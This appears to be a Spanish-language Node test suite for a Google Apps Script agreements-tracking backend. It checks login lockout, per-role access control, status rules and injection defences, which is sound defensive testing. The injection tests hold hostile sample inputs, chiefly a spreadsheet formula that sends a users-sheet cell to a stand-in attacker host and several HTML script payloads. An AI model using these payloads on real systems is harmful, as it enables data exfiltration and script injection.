/**
 * Pruebas del backend (Code.gs) sobre el simulador de Apps Script.
 * Ejecutar con:  node --test tests/
 */
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const { crearSimulador } = require('./simulador-gas');

const PUBLICAS_ESPERADAS = [
  'activarRecordatoriosAutomaticos', 'desactivarRecordatoriosAutomaticos', 'doGet', 'ejecutarAccion',
  'include', 'ingresoInicialAdministrador', 'procesarRecordatorios', 'setup'
].sort();

/** Crea un sistema inicializado con usuarios de cada rol y devuelve sus tokens. */
function sistemaConUsuarios() {
  const sim = crearSimulador();
  sim.comoEditor();
  sim.ctx.setup();
  sim.ctx.ingresoInicialAdministrador();
  sim.comoVisitante();

  const linea = sim.logs.find(l => l.startsWith('Administrador principal: '));
  const passAdmin = linea.split(' | ')[1];
  const admin = sim.llamar('login', [sim.propietario, passAdmin]);

  const crear = (correo, nombre, rol, subdireccion, jefatura) => {
    const r = sim.llamar('guardarUsuario', [{ correo, nombre, rol, subdireccion, activo: 'Sí', jefaturaDepartamento: jefatura || '' }], admin.token);
    return sim.llamar('login', [correo, r.contrasenaTemporal]).token;
  };
  const tokens = {
    admin: admin.token,
    operadorA: crear('op.a@ejemplo.com', 'Operador A', 'Operador', 'Subdirección de Recursos Humanos'),
    operadorB: crear('op.b@ejemplo.com', 'Operador B', 'Operador', 'Subdirección de Servicios Internos'),
    jefatura: crear('jef@ejemplo.com', 'Jefa Prestaciones', 'Jefatura', 'Subdirección de Recursos Humanos', 'Jefa de Prestaciones'),
    lector: crear('lector@ejemplo.com', 'Lector', 'Lector', 'Subdirección de Recursos Humanos')
  };
  // ana.hidalgo ya existe desde setup(); se le asigna contraseña para las pruebas por nombre.
  const ana = sim.llamar('restablecerContrasena', ['ana.hidalgo@merida.gob.mx'], admin.token);
  tokens.ana = sim.llamar('login', ['ana.hidalgo@merida.gob.mx', ana.contrasenaTemporal]).token;
  return { sim, tokens };
}

function crearAcuerdoAdmin(sim, tokens, extra) {
  const r = sim.llamar('crearAcuerdo', [Object.assign({
    tipo: 'Acuerdo', prioridad: 'Alta', descripcionAcuerdo: 'Revisar contratos',
    responsables: 'op.b@ejemplo.com', fechaLimite: '2030-01-15',
    subdireccionAsignada: ['Subdirección de Servicios Internos'], estatus: 'Pendiente'
  }, extra || {})], tokens.admin);
  return r.idAcuerdo;
}

// ---------------------------------------------------------------
// Superficie expuesta a google.script.run
// ---------------------------------------------------------------
test('sólo quedan públicas las funciones de entrada y las de mantenimiento protegidas', () => {
  const sim = crearSimulador();
  assert.deepEqual(sim.funcionesPublicas().sort(), PUBLICAS_ESPERADAS);
});

test('un visitante anónimo no puede ejecutar funciones de mantenimiento', () => {
  const sim = crearSimulador();
  sim.comoVisitante();
  for (const fn of ['setup', 'ingresoInicialAdministrador', 'activarRecordatoriosAutomaticos', 'desactivarRecordatoriosAutomaticos']) {
    assert.throws(() => sim.ctx[fn](), /editor de Apps Script/, fn);
  }
  assert.throws(() => sim.ctx.procesarRecordatorios({}), /editor/);
  assert.throws(() => sim.ctx.procesarRecordatorios({ triggerUid: '123' }), /editor/);
});

test('otra cuenta de Google (no propietaria) tampoco puede ejecutarlas', () => {
  const sim = crearSimulador();
  sim.usuarioActivo = 'intruso@ejemplo.com';
  assert.throws(() => sim.ctx.setup(), /editor/);
});

test('ejecutarAccion rechaza acciones internas', () => {
  const { sim, tokens } = sistemaConUsuarios();
  for (const accion of ['guardarSesion', 'guardarSesion_', 'getSheetData_', 'enviarCorreoCentralizado_', 'setup', 'constructor', '__proto__', 'toString']) {
    assert.throws(() => sim.llamar(accion, [], tokens.admin), /Acción no permitida/, accion);
  }
});

test('include sólo entrega parciales de la interfaz', () => {
  const sim = crearSimulador();
  assert.throws(() => sim.ctx.include('Code'), /no permitido/);
  assert.throws(() => sim.ctx.include('../Code'), /no permitido/);
  assert.ok(sim.ctx.include('Login').includes('login-view'));
});

test('doGet ya no permite incrustar la app en sitios de terceros', () => {
  const sim = crearSimulador();
  assert.equal(sim.ctx.doGet({}).xframe, undefined);
});

// ---------------------------------------------------------------
// Autenticación
// ---------------------------------------------------------------
test('arranque: sin credencial fija y con contraseña aleatoria distinta en cada ejecución', () => {
  const sim = crearSimulador();
  sim.comoEditor();
  sim.ctx.setup();
  sim.ctx.ingresoInicialAdministrador();
  sim.ctx.ingresoInicialAdministrador();
  const passes = sim.logs.filter(l => l.startsWith('Administrador principal: ')).map(l => l.split(' | ')[1]);
  assert.equal(passes.length, 2);
  assert.notEqual(passes[0], passes[1]);
  assert.ok(passes[0].length >= 16);
  sim.comoVisitante();
  assert.throws(() => sim.llamar('login', [sim.propietario, passes[0]]), /incorrectos/);
  assert.ok(sim.llamar('login', [sim.propietario, passes[1]]).token);
  // No quedan usuarios de demostración.
  const correos = sim.hoja('Usuarios').datos.slice(1).map(f => f[0]);
  assert.ok(!correos.includes('jefe.compras@merida.gob.mx'));
});

test('login: mismo mensaje para usuario inexistente y para cuenta sin contraseña', () => {
  const { sim, tokens } = sistemaConUsuarios();
  // Usuario existente sin contraseña (simula migración)
  const hoja = sim.hoja('Usuarios');
  hoja.appendRow(['sin.pass@ejemplo.com', 'Sin Pass', 'Lector', 'X', 'Sí', '', '', '']);
  const e1 = assert.throws(() => sim.llamar('login', ['noexiste@ejemplo.com', 'x']), /Usuario o contraseña incorrectos/);
  const e2 = assert.throws(() => sim.llamar('login', ['sin.pass@ejemplo.com', 'x']), /Usuario o contraseña incorrectos/);
  assert.ok(tokens.admin);
});

test('login: bloqueo tras 5 intentos fallidos', () => {
  const { sim } = sistemaConUsuarios();
  for (let i = 0; i < 5; i++) assert.throws(() => sim.llamar('login', ['op.a@ejemplo.com', 'mala']), /incorrectos/);
  assert.throws(() => sim.llamar('login', ['op.a@ejemplo.com', 'mala']), /Demasiados intentos/);
});

test('la caché de usuarios no guarda hashes de contraseña', () => {
  const { sim, tokens } = sistemaConUsuarios();
  sim.llamar('listarAcuerdos', [], tokens.operadorA);
  const contenido = JSON.stringify(sim.cache);
  assert.ok(!contenido.includes('sha256$'));
});

test('sin token no hay acceso a datos', () => {
  const { sim } = sistemaConUsuarios();
  assert.throws(() => sim.llamar('listarAcuerdos', [], null), /Sesión no válida/);
  assert.throws(() => sim.llamar('listarUsuarios', [], 'token-inventado'), /Sesión no válida/);
});

// ---------------------------------------------------------------
// Autorización por acuerdo (IDOR)
// ---------------------------------------------------------------
test('un Operador no ve ni modifica acuerdos de otra subdirección', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens);

  assert.ok(!sim.llamar('listarAcuerdos', [], tokens.operadorA).some(a => a.ID_Acuerdo === id));
  assert.equal(sim.llamar('obtenerAcuerdo', [id], tokens.operadorA), null);
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { estatus: 'En Proceso' }], tokens.operadorA), /sin acceso/);
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { subdireccionAsignada: ['Subdirección de Recursos Humanos'] }], tokens.operadorA), /sin acceso/);
  assert.throws(() => sim.llamar('agregarComentario', [id, 'hola'], tokens.operadorA), /sin acceso/);
  assert.throws(() => sim.llamar('agregarComentario', ['ACU-NO-EXISTE', 'hola'], tokens.operadorA), /sin acceso/);
  assert.throws(() => sim.llamar('enviarRecordatorioManualAcuerdo', [id], tokens.operadorA), /sin acceso/);
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { estatus: 'Cumplido', comentarioCambio: 'x' }], tokens.jefatura), /sin acceso/);

  // El Operador de la subdirección asignada sí puede.
  assert.ok(sim.llamar('listarAcuerdos', [], tokens.operadorB).some(a => a.ID_Acuerdo === id));
  assert.equal(sim.llamar('actualizarAcuerdo', [id, { estatus: 'En Proceso', avance: 30 }], tokens.operadorB).success, true);
});

test('el Lector no puede modificar ni comentar', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens, { subdireccionAsignada: ['Subdirección de Recursos Humanos'] });
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { estatus: 'En Proceso' }], tokens.lector), /permisos/);
  assert.throws(() => sim.llamar('agregarComentario', [id, 'x'], tokens.lector), /Lectores/);
});

test('responsables registrados por nombre se resuelven a su correo', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens, { responsables: 'Mtra. Ana Carolina Hidalgo Ortiz' });
  assert.ok(sim.llamar('listarAcuerdos', [], tokens.ana).some(a => a.ID_Acuerdo === id), 'Ana debe ver su acuerdo');
  sim.correos.length = 0;
  sim.llamar('enviarRecordatorioManualAcuerdo', [id], tokens.admin);
  assert.match(sim.correos[0].to, /ana\.hidalgo@merida\.gob\.mx/);
});

test('crearAcuerdo desde la interfaz siempre es Individual (no se puede colgar de una minuta)', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const r = sim.llamar('crearAcuerdo', [{ descripcionAcuerdo: 'x', prioridad: 'Media', origen: 'Minuta', folioMinuta: 'MIN-2026-001', responsables: 'op.a@ejemplo.com' }], tokens.operadorA);
  const a = sim.llamar('obtenerAcuerdo', [r.idAcuerdo], tokens.operadorA).acuerdo;
  assert.equal(a.Origen, 'Individual');
  assert.equal(a.Folio_Minuta, '');
  assert.match(a.ID_Acuerdo, /^ACU-IND-/);
});

// ---------------------------------------------------------------
// Inyección (fórmulas y HTML)
// ---------------------------------------------------------------
test('ningún texto del usuario se guarda como fórmula', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const malicioso = '=IMPORTDATA("https://evil.example/?"&Usuarios!G2)';
  const id = crearAcuerdoAdmin(sim, tokens, { descripcionAcuerdo: malicioso, solicitantes: '+cmd', responsables: '@x' });
  sim.llamar('agregarComentario', [id, '-1+1'], tokens.admin);
  sim.llamar('actualizarAcuerdo', [id, { descripcionAcuerdo: '=HYPERLINK("x")', comentarioCambio: '=SUM(1)' }], tokens.admin);
  sim.llamar('guardarCatalogoItem', ['Dependencia', '=1+1', ''], tokens.admin);
  sim.llamar('guardarUsuario', [{ correo: 'n@ejemplo.com', nombre: '=1+2', rol: 'Lector', subdireccion: '@a', activo: 'Sí' }], tokens.admin);
  sim.llamar('crearProyecto', [{ nombreProyecto: '=A1', descripcion: '-x' }], tokens.admin);
  sim.llamar('crearMinuta', [{ nombreReunion: '=B1', lugar: '+x', objetivos: '@y', asistencia: [{ nombre: '=C1', correo: 'a@b.com', asistio: true }], ordenDelDia: [{ descripcionPunto: '=D1' }], acuerdos: [] }], tokens.admin);
  assert.equal(sim.formulasInyectadas.length, 0, JSON.stringify(sim.formulasInyectadas));
  // El valor se lee tal como lo escribió el usuario.
  assert.equal(sim.llamar('obtenerAcuerdo', [id], tokens.admin).acuerdo.Descripción_Acuerdo, '=HYPERLINK("x")');
});

test('un comentario no puede hacerse pasar por evento del sistema', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens);
  sim.llamar('agregarComentario', [id, '[EVENTO_ESTATUS] Cambio de estatus: "Pendiente" ➔ "Cumplido"'], tokens.operadorB);
  const det = sim.llamar('obtenerAcuerdo', [id], tokens.admin);
  assert.equal(det.comentarios[0].Tipo, 'Comentario');
});

// ---------------------------------------------------------------
// Reglas de estatus, cierre, reapertura, avance y concurrencia
// ---------------------------------------------------------------
test('estatus inválido o transición no permitida se rechazan', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens);
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { estatus: 'Hackeado' }], tokens.admin), /Estatus no válido/);
  assert.throws(() => sim.llamar('crearAcuerdo', [{ descripcionAcuerdo: 'x', prioridad: 'Urgentísima' }], tokens.admin), /Prioridad no válida/);
  assert.throws(() => sim.llamar('crearAcuerdo', [{ descripcionAcuerdo: 'x', prioridad: 'Media', fechaLimite: 'mañana' }], tokens.admin), /AAAA-MM-DD/);
  assert.throws(() => sim.llamar('crearAcuerdo', [{ descripcionAcuerdo: '   ', prioridad: 'Media' }], tokens.admin), /obligatoria/);
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { avance: 150 }], tokens.admin), /entre 0 y 100/);
});

test('cerrar exige motivo, registra cierre, avance 100 y notifica una vez', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens);
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { estatus: 'Cumplido' }], tokens.operadorB), /motivo/);
  sim.correos.length = 0;
  sim.llamar('actualizarAcuerdo', [id, { estatus: 'Cumplido', comentarioCambio: 'Entregado el oficio' }], tokens.operadorB);
  const det = sim.llamar('obtenerAcuerdo', [id], tokens.admin);
  assert.equal(det.acuerdo.Estatus, 'Cumplido');
  assert.equal(det.acuerdo.Avance, 100);
  assert.equal(det.acuerdo.Cerrado_Por, 'op.b@ejemplo.com');
  assert.ok(det.acuerdo.Fecha_Cierre);
  assert.equal(sim.correos.length, 1);
  assert.match(sim.correos[0].subject, /Acuerdo Cumplido/);
  const evento = det.comentarios.find(c => c.Tipo === 'Evento_Estatus');
  assert.match(evento.Comentario, /Motivo: Entregado el oficio/);
});

test('sólo el Administrador reabre, con motivo, y se limpia el cierre', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens);
  sim.llamar('actualizarAcuerdo', [id, { estatus: 'Cumplido', comentarioCambio: 'ok' }], tokens.operadorB);
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { estatus: 'En Proceso', comentarioCambio: 'x' }], tokens.operadorB), /Sólo un Administrador/);
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { estatus: 'Pendiente', comentarioCambio: 'x' }], tokens.admin), /No se permite/);
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { estatus: 'En Proceso' }], tokens.admin), /motivo/);
  sim.llamar('actualizarAcuerdo', [id, { estatus: 'En Proceso', comentarioCambio: 'Faltó un anexo' }], tokens.admin);
  const a = sim.llamar('obtenerAcuerdo', [id], tokens.admin).acuerdo;
  assert.equal(a.Estatus, 'En Proceso');
  assert.equal(a.Fecha_Cierre, '');
  assert.equal(a.Cerrado_Por, '');
});

test('transiciones permitidas por rol llegan al cliente', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens);
  assert.deepEqual(Array.from(sim.llamar('obtenerAcuerdo', [id], tokens.operadorB).transicionesPermitidas), ['En Proceso', 'Cumplido', 'Cancelado']);
  sim.llamar('actualizarAcuerdo', [id, { estatus: 'Cancelado', comentarioCambio: 'ya no aplica' }], tokens.admin);
  assert.deepEqual(Array.from(sim.llamar('obtenerAcuerdo', [id], tokens.operadorB).transicionesPermitidas), []);
  assert.deepEqual(Array.from(sim.llamar('obtenerAcuerdo', [id], tokens.admin).transicionesPermitidas), ['Pendiente']);
});

test('control de versión: no se pisan cambios concurrentes', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens);
  const version = sim.llamar('obtenerAcuerdo', [id], tokens.admin).acuerdo.Version;
  // Otra persona modifica (forzamos una versión distinta en la hoja)
  const hoja = sim.hoja('Acuerdos');
  const col = hoja.datos[0].indexOf('Fecha_Modificación');
  const fila = hoja.datos.findIndex(f => f[0] === id);
  hoja.datos[fila][col] = '2000-01-01 00:00:00';
  assert.throws(() => sim.llamar('actualizarAcuerdo', [id, { avance: 50, versionEsperada: version }], tokens.admin), /Otra persona/);
  // Con la versión vigente sí se guarda
  const vigente = sim.llamar('obtenerAcuerdo', [id], tokens.admin).acuerdo.Version;
  assert.equal(sim.llamar('actualizarAcuerdo', [id, { avance: 50, versionEsperada: vigente }], tokens.admin).success, true);
});

test('prórroga: conserva la fecha original y deja evento en el historial', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens, { fechaLimite: '2030-01-15' });
  sim.llamar('actualizarAcuerdo', [id, { fechaLimite: '2030-02-01', comentarioCambio: 'Solicitud de la subdirección' }], tokens.admin);
  sim.llamar('actualizarAcuerdo', [id, { fechaLimite: '2030-03-01' }], tokens.admin);
  const det = sim.llamar('obtenerAcuerdo', [id], tokens.admin);
  assert.equal(det.acuerdo.Fecha_Límite, '2030-03-01');
  assert.equal(det.acuerdo.Fecha_Límite_Original, '2030-01-15');
  const prorrogas = det.comentarios.filter(c => c.Tipo === 'Evento_Prorroga');
  assert.equal(prorrogas.length, 2);
  assert.match(prorrogas[0].Comentario, /2030-01-15 ➔ 2030-02-01\. Motivo: Solicitud/);
});

test('Operador y Jefatura no pueden cambiar descripción ni fecha límite', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens);
  sim.llamar('actualizarAcuerdo', [id, { descripcionAcuerdo: 'cambiada', fechaLimite: '2099-01-01', prioridad: 'Baja' }], tokens.operadorB);
  const a = sim.llamar('obtenerAcuerdo', [id], tokens.admin).acuerdo;
  assert.equal(a.Descripción_Acuerdo, 'Revisar contratos');
  assert.equal(a.Fecha_Límite, '2030-01-15');
  assert.equal(a.Prioridad, 'Alta');
});

// ---------------------------------------------------------------
// Minutas
// ---------------------------------------------------------------
test('editar una minuta no reinicia el estatus de sus acuerdos ni pierde el bloqueo', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const r = sim.llamar('crearMinuta', [{
    nombreReunion: 'Comité', fecha: '2026-12-01', asistencia: [], ordenDelDia: [],
    acuerdos: [{ descripcionAcuerdo: 'Acuerdo de minuta', prioridad: 'Media', fechaLimite: '2030-01-01', subdireccionAsignada: 'Subdirección de Servicios Internos', estatus: 'Pendiente' }]
  }], tokens.admin);
  const acu = sim.llamar('listarAcuerdos', [{ folioMinuta: r.folio }], tokens.admin)[0];
  sim.llamar('actualizarAcuerdo', [acu.ID_Acuerdo, { estatus: 'En Proceso' }], tokens.admin);

  sim.erroresBloqueo.length = 0;
  // Cliente anterior: reenviaba estatus 'Pendiente' para todos los acuerdos
  sim.llamar('actualizarMinuta', [r.folio, {
    nombreReunion: 'Comité (editado)',
    acuerdos: [{ idAcuerdo: acu.ID_Acuerdo, descripcionAcuerdo: 'Acuerdo de minuta (editado)', prioridad: 'Media', fechaLimite: '2030-01-01', subdireccionAsignada: 'Subdirección de Servicios Internos', estatus: 'Pendiente' }]
  }], tokens.admin);
  const despues = sim.llamar('obtenerAcuerdo', [acu.ID_Acuerdo], tokens.admin).acuerdo;
  assert.equal(despues.Estatus, 'En Proceso');
  assert.equal(despues.Descripción_Acuerdo, 'Acuerdo de minuta (editado)');
  assert.equal(sim.erroresBloqueo.length, 0, sim.erroresBloqueo.join('; '));
  assert.equal(sim.bloqueoTomado, false);
});

test('el PDF de la minuta escapa el HTML de los datos', () => {
  const { sim, tokens } = sistemaConUsuarios();
  let htmlCapturado = '';
  const original = sim.ctx.Utilities.newBlob;
  sim.ctx.Utilities.newBlob = (contenido, tipo) => { if (tipo === 'text/html') htmlCapturado = contenido; return original(contenido); };
  const r = sim.llamar('crearMinuta', [{ nombreReunion: '<script>alert(1)</script>', asistencia: [{ nombre: '<img src=x onerror=1>', correo: 'a@b.com', asistio: true }], ordenDelDia: [], acuerdos: [] }], tokens.admin);
  sim.llamar('enviarMinutaPorCorreo', [r.folio], tokens.admin);
  assert.ok(!htmlCapturado.includes('<script>alert(1)</script>'));
  assert.ok(!htmlCapturado.includes('<img src=x'));
  assert.ok(htmlCapturado.includes('&lt;script&gt;'));
});

// ---------------------------------------------------------------
// Recordatorios
// ---------------------------------------------------------------
test('recordatorio manual: espera mínima y no aplica a cerrados', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const id = crearAcuerdoAdmin(sim, tokens);
  sim.llamar('enviarRecordatorioManualAcuerdo', [id], tokens.operadorB);
  assert.throws(() => sim.llamar('enviarRecordatorioManualAcuerdo', [id], tokens.operadorB), /Espere/);
  delete sim.cache['RECORDATORIO_MANUAL_' + id];
  sim.llamar('actualizarAcuerdo', [id, { estatus: 'Cancelado', comentarioCambio: 'x' }], tokens.admin);
  assert.throws(() => sim.llamar('enviarRecordatorioManualAcuerdo', [id], tokens.operadorB), /cerrado/);
});

test('recordatorios automáticos: vencidos y por vencer, una vez al día', () => {
  const { sim, tokens } = sistemaConUsuarios();
  const vencido = crearAcuerdoAdmin(sim, tokens, { fechaLimite: '2020-01-01', fechaInicio: '2019-12-01' });
  crearAcuerdoAdmin(sim, tokens, { fechaLimite: '2099-01-01' }); // lejano: no se recuerda
  const cerrado = crearAcuerdoAdmin(sim, tokens, { fechaLimite: '2020-01-01', fechaInicio: '2019-12-01' });
  sim.llamar('actualizarAcuerdo', [cerrado, { estatus: 'Cumplido', comentarioCambio: 'x' }], tokens.admin);

  sim.comoEditor();
  sim.ctx.activarRecordatoriosAutomaticos();
  assert.equal(sim.activadores.length, 1);
  const uid = sim.activadores[0].getUniqueId();
  sim.comoVisitante();

  sim.correos.length = 0;
  sim.ctx.procesarRecordatorios({ triggerUid: uid });   // ejecución del activador real
  assert.equal(sim.correos.length, 1);
  assert.match(sim.correos[0].subject, new RegExp(vencido));
  assert.match(sim.correos[0].subject, /VENCIDO/);

  sim.ctx.procesarRecordatorios({ triggerUid: uid });
  assert.equal(sim.correos.length, 1, 'no se repite el mismo día');
});

// ---------------------------------------------------------------
// Catálogos, usuarios y KPIs
// ---------------------------------------------------------------
test('catálogos: tipos válidos, jefatura con padre existente y estatus base protegidos', () => {
  const { sim, tokens } = sistemaConUsuarios();
  assert.throws(() => sim.llamar('guardarCatalogoItem', ['Rol', 'Administrador', ''], tokens.admin), /no válido/);
  assert.throws(() => sim.llamar('guardarCatalogoItem', ['Jefatura', 'Jefe X', 'Subdirección Inventada'], tokens.admin), /Subdirección existente/);
  assert.throws(() => sim.llamar('eliminarCatalogoItem', ['Estatus', 'Cumplido'], tokens.admin), /no pueden eliminarse/);
  assert.throws(() => sim.llamar('guardarCatalogoItem', ['Etapa', 'Nueva', ''], tokens.operadorA), /Administradores/);
});

test('un Administrador no puede desactivarse ni quitarse el rol a sí mismo', () => {
  const { sim, tokens } = sistemaConUsuarios();
  assert.throws(() => sim.llamar('guardarUsuario', [{ correo: sim.propietario, nombre: 'Yo', rol: 'Lector', activo: 'Sí' }], tokens.admin), /propia cuenta/);
  assert.throws(() => sim.llamar('guardarUsuario', [{ correo: sim.propietario, nombre: 'Yo', rol: 'Administrador', activo: 'No' }], tokens.admin), /propia cuenta/);
});

test('generar credenciales pendientes exige sesión de Administrador', () => {
  const { sim, tokens } = sistemaConUsuarios();
  assert.throws(() => sim.llamar('generarCredencialesUsuariosExistentes', ['cualquier-secreto'], null), /Sesión no válida/);
  assert.throws(() => sim.llamar('generarCredencialesUsuariosExistentes', [], tokens.operadorA), /Administradores/);
  assert.equal(sim.llamar('generarCredencialesUsuariosExistentes', [], tokens.admin).success, true);
});

test('KPIs usan la fecha de cierre real y cuentan vencidos', () => {
  const { sim, tokens } = sistemaConUsuarios();
  crearAcuerdoAdmin(sim, tokens, { fechaLimite: '2020-01-01', fechaInicio: '2019-12-01' });
  const id = crearAcuerdoAdmin(sim, tokens);
  sim.llamar('actualizarAcuerdo', [id, { estatus: 'Cumplido', comentarioCambio: 'ok' }], tokens.admin);
  // Una edición posterior no debe mover el mes de cierre
  sim.llamar('actualizarAcuerdo', [id, { prioridad: 'Baja' }], tokens.admin);
  const k = sim.llamar('obtenerKPIsDashboard', [], tokens.admin);
  assert.equal(k.vencidos, 1);
  assert.equal(k.cumplidos, 1);
  const adm = sim.llamar('obtenerKPIsAdminDashboard', [], tokens.admin);
  assert.equal(adm.totalCerradosGeneral, 1);
  assert.equal(Object.values(adm.atendidosPorMes).reduce((x, y) => x + y, 0), 1);
});
